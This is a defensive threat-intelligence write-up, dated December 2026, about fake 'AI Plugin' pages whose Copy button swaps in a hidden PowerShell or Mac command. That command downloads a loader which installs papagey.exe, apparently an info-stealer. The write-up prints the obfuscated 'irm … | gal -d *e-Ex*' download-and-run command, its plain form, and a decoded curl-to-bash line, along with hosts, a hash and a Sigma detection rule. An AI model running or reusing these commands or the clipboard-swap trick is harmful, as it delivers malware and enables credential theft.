# Fake "AI Plugin" Pages Copy a Hidden ClickFix Command That Installs an Info-Stealer on Windows

Category: infrastructure-setup-patterns  
Published: 2026-12-17  
Write-up: https://github.com/scoope3/groundwork/tree/main/cases/fake-ai-plugin-clickfix

A page that offers an "AI Plugin" asks its visitors to paste one short line into PowerShell or the Mac Terminal. The line on the page names `claude[.]com` and looks harmless, but the Copy button next to it puts a different command on the clipboard, and that command downloads a script from another host and runs it.

On Windows the script fetches a program called papagey.exe and tries to start it. The program was read on an analysis machine and never run, and I judge it to be a loader for an info-stealer. A public write-up describes one infection, and by that account the path to the page starts with a YouTube video that promises ChatGPT Plus for free.

![hand\-drawn diagram from a youtube video over a guide page and a fake plugin page to the visitor\'s pc and papagey\.exe](images/1613f49260e2.png)

*The path on Windows\. Dashed steps were not seen\. The write\-up says the video\'s link led to the fake page and names no guide page*

## The lure

The video is titled "How to Get ChatGPT Plus for FREE in 2026 (GPT-6.2 Astra + Full Guide)". By YouTube's own record it went up on 2026-12-07, and it was still public and playable on 2026-12-12. Nothing found shows whether the channel's owner or somebody else posted it.

The description links to a "setup guide" on `rekonise[.]com`, which keeps its link locked until the visitor subscribes to the channel, then likes and comments on the video. It stayed locked in the sandbox, so where it leads is still open.

![link unlock page with the subscribe step the like and comment step and the locked link marked](images/6469b1e010af.png)

*The guide page on 2026\-12\-12\, user name covered\. \(1\) Subscribe\. \(2\) Like and comment\. \(3\) The link stays locked until both are done*

The rest of the path comes from that write-up, a public GitHub repository named fake-ai-plugin-infostealer. It says the link in the video's description led to `plugin-share[.]net`, and it doesn't mention the guide page.

In December `plugin-share[.]net` and `my-pluginshare[.]net` served the same page, titled "AI Plugin" with the line "One plugin. Every AI." An earlier version sat on `share-plugins[.]com` in November. Loaded in the sandbox on 2026-12-12, `my-pluginshare[.]net` answered with this page, which promises "Full API access with no usage limits" and gives one command for Windows and one for the Mac.

## The command

The text behind the Copy button comes from the page's own address `/api/install`. For each system the answer holds one text to display and another to copy, and the picture shows it under the page itself.

![fake ai plugin page above the stored answer that holds the display text and the copy text for each system](images/1105824ce2f9.png)

*Top\, the lines shown for Windows \(1\) and the Mac \(3\)\, and the button \(2\)\. Bottom\, what is copied\, with line breaks added and the address defanged*

The Copy button is where the switch happens, and this is the code behind it in the page source.

![javascript in a code editor with the lines that write the copy text to the clipboard marked](images/aa423171143b.png)

*The page\'s source in a code editor\, with my note on line 1403\. Two long lines run out of the picture*

Line 1403 picks up the text meant for copying and line 1394 puts it on the clipboard, so the visitor reads one command and pastes another. Line 1404 reports each copy to the page's own `/api/track` address, together with the system, which lets whoever runs the page count how often the button is used.

This is the Windows command as copied:

```
irm dev-gitools[.]pro|&(gal -d *e-Ex*)
```

`irm` downloads a text, and the rest of the line runs it. `gal -d *e-Ex*` asks PowerShell for the short name of any command whose full name contains "e-Ex", which gives `iex`, the short name of `Invoke-Expression`. Written out plainly, the command is this:

```
irm dev-gitools[.]pro | iex
```

It runs whatever text the host sends back, so the host decides what happens. The part with `gal` keeps `iex` out of the command, probably to get past people and tools that look for it.

The Mac command hides its content in base64, which CyberChef turns back into a readable command.

![cyberchef with a base64 input and the decoded curl command marked](images/34892a5a4457.png)

*The base64 text from the Mac command in CyberChef\. The second recipe step only defangs the address\. Don\'t run the input*

The decoded command downloads a script from `appload19[.]tools` and runs it in bash. The November page copied commands of the same two kinds, with `supportpromo[.]shop` for Windows and `getpkg0[.]tools` for the Mac.

## The scripts

Run in a sandbox on 2026-12-12, the Windows script downloaded a ZIP archive, unpacked papagey.exe from it and called `Start-Process` on it. The host was live and sent the script over plain HTTP. The sandbox was a virtual machine where a stub logged the script's call to start a program and did not carry it out, so papagey.exe never ran there. These are the lines that unpack and start it.

![powershell in a code editor with the lines that unpack the archive and start the program marked](images/c58167420f85.png)

*Lines 270 to 290 of the Windows script in a code editor\, with my notes on lines 273 and 289*

The script calls itself "Package Setup" and prints progress messages like an installer. Because it hides errors from the call that starts the program, it prints "Application started" even if the start fails.

Fetched on its own, from a path on the same host that starts with `/aiplug/`, the archive holds papagey.exe and nothing else. The write-up lists a papagey.exe and an archive too, both of other sizes.

| File | Size of my copy | In the write-up |
|---|---|---|
| Windows script | 10,966 bytes | not compared |
| Mac script | 2,255 bytes | not compared |
| ZIP archive | 588,707 bytes | 631,433 bytes |
| papagey.exe | 840,192 bytes | 895,488 bytes |

The two programs are therefore different files, and it is not shown that they were built from the same code.

The Windows script that urlscan.io stored on 2026-12-07 has 10,954 bytes, so it is a different file from mine too, and a line-by-line comparison shows where the two copies part.

![two copies of a powershell script side by side in a code editor with the differing names coloured](images/b7a50fe6a88e.png)

*Lines 19 to 29 of the Windows script in copies from 2026\-12\-07 and 2026\-12\-12\. Red and green mark what differs*

The host name is cut into parts at other places, and the variables, the folder, the ZIP file and the last part of the download address have new random names. Nothing else differs, which makes the hash of the script a poor indicator. The `/aiplug/` folder stays the same, and so does the file `session.log` that both copies write into their folder under `%TEMP%`. At the end the script tries to remove the ZIP file and its folder under `%LOCALAPPDATA%`, but it leaves `session.log` in place.

The Mac script, which was read and not run, is the same file that urlscan.io stored on 2026-12-07, a copy of an installer for a developer tool under a made-up name. The archive it asks for returned a 404 error for both kinds of Mac processor, arm64 and x64, so the script stops at that download. Further on it would also stop on a variable that is never set.

That suggests this script is a decoy for visitors that are not a Mac, and what a real Mac receives is not known. Public scans of the host show bash scripts posing as installers named Korcore, Ranlink and Lomkit, the fetched one among them. They sit at short random paths, and the archive address in the fetched script is shaped like a GitHub release download.

## The payload

The program papagey.exe was read on a REMnux analysis machine, where the archive and the program matched the copies from the sandbox. This is the program's SHA-256:

```
bcb81eab0e6257d6b4b1e96ac961ed8017be94bd89766adf35eaceda12d2f274
```

The table shows what some of its decoded strings contain and how I read them.

| Decoded from papagey.exe | My reading |
|---|---|
| The path of dllhost.exe, a standard Windows program, and the Windows functions that write code into another process and start it there | A loader that starts dllhost.exe and injects a library into it |
| The server name `tech-nano-plugins[.]net` next to the names of Windows web functions and the word POST, with port 443 | Stolen data probably goes to this server |

The order of the injection steps was not recovered and the injection was never observed. No web path for the server was found, and the server was not contacted.

The inner library, rebuilt from the program, is in my judgement an info-stealer. My confidence is high for that kind of malware, but the read does not identify the family.

The write-up reports that sessions taken from the infected computer were used about four hours later to post fake crypto-casino ads, an account I have not checked.

## Infrastructure

The `/api/install` answers tie each fake page to its script hosts. The November page and the December page each have their own pair, one host for Windows and one for the Mac.

![hand\-drawn board of the november and december pages with their windows and mac script hosts](images/96391b7fb6c2.png)

*Which script hosts the copied lines of each page point to\. The dashed host shares only the folder name*

The Windows script fetches its archive from the folder `/aiplug/`, and that name leads to a third host, `plugin-tool[.]pro`. Public scans of it from 2026-12-01 show addresses in a folder with the same name, and the two stored scans hold only an error page and a block page.

The registration records follow, with the state of each host as it was found on 2026-12-12.

| Host | Registered | Registrar | State |
|---|---|---|---|
| `share-plugins[.]com` | 2026-11-13 | NameSilo | 522 error |
| `plugin-share[.]net` | 2026-12-03 | Internet Domain Service BS | did not resolve |
| `my-pluginshare[.]net` | 2026-12-07 | Internet Domain Service BS | served the fake page |
| `supportpromo[.]shop` | 2025-11-23 | REG.RU | name servers read as expired |
| `plugin-tool[.]pro` | 2026-11-30 | Eranet | name servers read as domain-suspended |
| `dev-gitools[.]pro` | 2026-12-03 | Eranet | served the Windows script |
| `getpkg0[.]tools` | 2026-11-08 | Dynadot | on hold at the registry, no name servers |
| `appload19[.]tools` | 2026-11-30 | Dynadot | served the Mac script |
| `tech-nano-plugins[.]net` | 2026-12-04 | SGADDRESS PTE. LTD. | not contacted |

On 2026-12-17 all three page hosts resolved, `plugin-share[.]net` among them.

![timeline of nine hosts with registration dates and first public scans in november and december 2026](images/7fa92cf6a2f0.png)

*When nine of the hosts were registered and first seen in a public scan on record\. A scan date is not the first day of use*

For the page and script hosts in the table, the public scans on record begin within six days of registration. The exception is `supportpromo[.]shop`, which was about a year old when it was first scanned.

`my-pluginshare[.]net` was registered at 16:55 UTC, about 55 minutes after the video went up, so the guide's link probably did not lead there at first. A public scan of that host on 2026-12-08 carried a tracking tag in its address, and the tag's value resembles the name of the video's channel but does not match it.

The front page of `appload19[.]tools` is almost empty, and searching urlscan.io for the hash of that page turns up other hosts too.

![urlscan search for a page hash with thirteen results on four hosts and one row of each marked](images/4f1eba11f461.png)

*The search on 2026\-12\-24\, last 30 days only\. \(1\) The Mac script host\. \(2\) Hosts from the other case\. Don\'t open the addresses*

On 2026-12-12 the same search returned scans of six domains, and four of them are delivery hosts from [windows-defender-cc-lure-repos](../windows-defender-cc-lure-repos/), a case about lure repositories on GitHub. From that I infer that the two campaigns use the same delivery back end, whether one group runs it or it is offered as a service to several. The evidence is weak, because an almost empty page says little about who made it, and a shared back end is not shown.

The indicator list also holds two more loader script hosts, `devtool[.]ruball[.]cl` and `installs78[.]tools`, which were added on 2026-12-22.

## Reach

No figure was found for how many people ran the command, and none of the numbers below counts victims. The guide page has counters of its own, which can be seen in its picture under The lure.

The page counted 965 unlocks on 2026-12-12. An unlock means that somebody was handed the hidden link, so the number doesn't show distinct people or infections, although the page itself speaks of people. The page doesn't say which counter "+702 this week" belongs to. Nothing seen so far shows that the hidden link leads to the fake page.

The view count of the guide page was 4,515 on 2026-12-12, which the page shows as 4.5K, and YouTube's record of the video showed 10,341 views that day. Both are counts of views. The write-up describes one infected computer.

## Recap

The numbers are the same as in the first drawing.

1. A YouTube video promises ChatGPT Plus for free and links to a guide page, which asks for a subscription, a like and a comment.
2. The write-up says the link in the video's description led to a fake "AI Plugin" page. It doesn't mention the guide page, and where the guide's hidden link leads was not seen.
3. The page shows a line with `claude[.]com`, but its Copy button puts another command on the clipboard, and the visitor pastes that into PowerShell.
4. The command fetches a script from `dev-gitools[.]pro` and runs it.
5. The script downloads a ZIP archive with papagey.exe from the same host.
6. It unpacks papagey.exe and tries to start it.
7. The strings in papagey.exe suggest that it injects an info-stealer into dllhost.exe.
8. Stolen data probably goes to `tech-nano-plugins[.]net`. Steps 7 and 8 were never observed.

The hosts changed between November and December while the form of the copied Windows command stayed the same, so look for `gal -d *e-Ex*` in PowerShell logs as well as for the host names.

## Detection

These rows rest on the page, the Windows script as run under stubs, the Mac script as read and the static read of papagey.exe, and none was tested on recorded events of the attack. The write-up reports two of them on the infected computer, the copied command in the PowerShell history and `session.log` under `%TEMP%`.

### Endpoint artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `irm dev-gitools[.]pro\|&(gal -d *e-Ex*)`, where `gal -d *e-Ex*` stays the same when the host changes |
| PowerShell Operational, script block logging on | 4104 | `ScriptBlockText` | `Package Setup`, `Expand-Archive`, `Start-Process` and `Application started` in one script |
| Sysmon | 11 | `Image`, `TargetFilename` | `powershell.exe` writing `session.log` into a folder with a random name under `%TEMP%` |
| Sysmon | 11 | `Image`, `TargetFilename` | `powershell.exe` writing `papagey.exe` |
| Sysmon | 1 | `Image` | `papagey.exe` |
| Sysmon, set to record SHA-256 | 1 | `Hashes` | `bcb81eab0e6257d6b4b1e96ac961ed8017be94bd89766adf35eaceda12d2f274` |
| Sysmon | 1 | `ParentImage`, `Image` | `papagey.exe` starting `dllhost.exe`, inferred from the strings of the program |
| Terminal history of a Mac | none | Command | `echo` with a base64 text that goes into `base64` and decodes to `appload19[.]tools` or `getpkg0[.]tools` |

### Network artifacts

| Log | Event ID | Field | Value |
|---|---|---|---|
| Sysmon | 22 | `Image`, `QueryName` | `powershell.exe` asking for `dev-gitools[.]pro` or `supportpromo[.]shop` |
| Web proxy | none | URL | `dev-gitools[.]pro` over plain HTTP, then a path on the same host that starts with `/aiplug/` |
| Web proxy that reads encrypted traffic | none | URL | `/api/install` and then `/api/track` on one of the fake plugin page hosts listed under Indicators |
| DNS server | none | Query name | `appload19[.]tools` or `getpkg0[.]tools`, asked for by a Mac |
| Sysmon | 22 | `QueryName` | `tech-nano-plugins[.]net`, decoded from the program and never seen in use |

### Sigma rules

Downloaded Text Run Through a Wildcard Command Lookup, experimental, for the first endpoint row.

```yaml
title: Downloaded Text Run Through a Wildcard Command Lookup
id: f79eb162-a46a-4c94-bb1b-785414cf26b8
status: experimental
description: |
    A script block downloads with the REST download command of PowerShell and runs a command that it finds with a wildcard.
    The wildcard can give the command that runs text, so the name of that command never appears.
author: LOLHub
date: 2026-12-26
license: CC-BY-4.0
tags:
    - attack.execution
    - attack.stealth
    - attack.t1059.001
    - attack.t1204.004
    - attack.t1027.010
    - lolhub.readme-paste-trap
    - groundwork.windows-defender-cc-lure-repos
    - groundwork.fake-ai-plugin-clickfix
logsource:
    product: windows
    category: ps_script
    definition: PowerShell script block logging must be switched on (event 4104)
detection:
    selection_lookup:
        ScriptBlockText|re|i: '&\s*\(\s*(gcm|gal|Get-Command|Get-Alias)\s+(-[a-z]+\s+)?["'']?(i[nvokexprs-]*)?[*?][invokexprs*?-]*["'']?[\s)]'
    selection_piped:
        ScriptBlockText|re|i: '\b(irm|Invoke-RestMethod)\b[^;\r\n]*\|\s*&\s*\('
    selection_first:
        ScriptBlockText|re|i: '&\s*\([^)\r\n]*\)[^;|\r\n]*\b(irm|Invoke-RestMethod)\b'
    condition: selection_lookup and (selection_piped or selection_first)
falsepositives:
    - Training, test and hunting scripts that hold this trick as text
level: medium
```

## Defense

**If you ran the command**

- Take the computer off the network, and from a different device that you trust change the passwords you used or saved in its browsers, starting with e-mail and banking, and sign out every other session.
- Treat every site where you were signed in on that computer as exposed, since the write-up describes stolen sessions being used within hours.
- Reinstalling Windows is the safer course, because not everything the program does once it runs is known.
- What the script installs on a Mac is not known, so take the same steps with the passwords and sessions and have the computer checked.

**For defenders**

- Search proxy and DNS logs for `plugin-share[.]net`, `my-pluginshare[.]net`, `share-plugins[.]com`, `dev-gitools[.]pro`, `plugin-tool[.]pro`, `supportpromo[.]shop`, `appload19[.]tools`, `getpkg0[.]tools`, `devtool[.]ruball[.]cl`, `installs78[.]tools` and `tech-nano-plugins[.]net`. Finding nothing does not prove that a computer is clean.
- Search files for papagey.exe and for its SHA-256 given above, and keep in mind that the write-up's copy has different bytes under the same name.
- If you see papagey.exe start dllhost.exe, that would fit the reading of the program on this page, which is inferred from its strings and was never observed.
- Tell users that a page which asks them to paste a command into PowerShell or Terminal to get an AI subscription is a warning sign, and that what the Copy button puts on the clipboard can differ from the text on the screen.

## Background

The public repository fake-ai-plugin-infostealer, the write-up of one infection cited above, gave the lead to this campaign and is credited for it. The rest of this page rests on sandbox loads, a static read of papagey.exe and public records.

## Unknowns

The landing pages and the loader hosts were loaded in a sandbox, where the Windows loader script ran under stubs and the start of papagey.exe was blocked. The Mac script was read without running it. The program papagey.exe was read statically and never run, so its injection into dllhost.exe, its role as an info-stealer and the role of `tech-nano-plugins[.]net` are inferred from decoded strings, and that server was not contacted.

Where the guide's hidden link leads, what a real Mac receives and which malware family this is were not established, and the write-up's own account was not checked. It is not known who runs these hosts, who posted the video or how many people ran the command.

## Notes

- Each host is listed by its role, so a fake plugin page host serves the page with the Copy button and a loader script host serves the script that the copied command fetches. The decoded server name is the one read out of papagey.exe.
- The SHA-256 of papagey.exe on this page comes from the copy the analysis machine received on 2026-12-12. The write-up's archive and program have other hashes, and it is not shown how the two files relate.

## Indicators

You can find all 11 indicators for this case in [indicators.csv](indicators.csv).

| Indicator | Type | Role |
| --- | --- | --- |
| `tech-nano-plugins[.]net` | domain | decoded server name |
| `dev-gitools[.]pro` | domain | loader script host |
| `supportpromo[.]shop` | domain | loader script host |
| `plugin-tool[.]pro` | domain | loader script host |
| `appload19[.]tools` | domain | loader script host |
| `getpkg0[.]tools` | domain | loader script host |
| `devtool[.]ruball[.]cl` | domain | loader script host |
| `installs78[.]tools` | domain | loader script host |
| `my-pluginshare[.]net` | domain | fake plugin page host |
| `plugin-share[.]net` | domain | fake plugin page host |
| `share-plugins[.]com` | domain | fake plugin page host |
